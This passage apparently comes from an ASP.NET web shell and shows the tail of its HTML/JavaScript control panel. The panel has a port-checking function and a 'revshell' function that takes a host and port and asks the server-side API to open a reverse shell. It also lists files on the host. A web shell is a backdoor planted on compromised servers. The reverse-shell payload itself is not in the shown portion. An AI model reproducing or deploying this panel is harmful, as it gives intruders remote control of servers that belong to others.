    if (!h || !p) return;
    document.getElementById('netout').textContent = 'Checking ' + h + ':' + p + '...';
    api({a: 'port', h: h, p: p}, function(t) { document.getElementById('netout').textContent = t; });
}

function revshell() {
    var h = document.getElementById('rs_host').value;
    var p = document.getElementById('rs_port').value;
    if (!h || !p) return;
    document.getElementById('rsout').textContent = 'Generating...';
    api({a: 'revshell', h: h, p: p}, function(t) { document.getElementById('rsout').textContent = t; });
}

ls();
</script></body></html>";
    Response.Write(html);
}
</script>
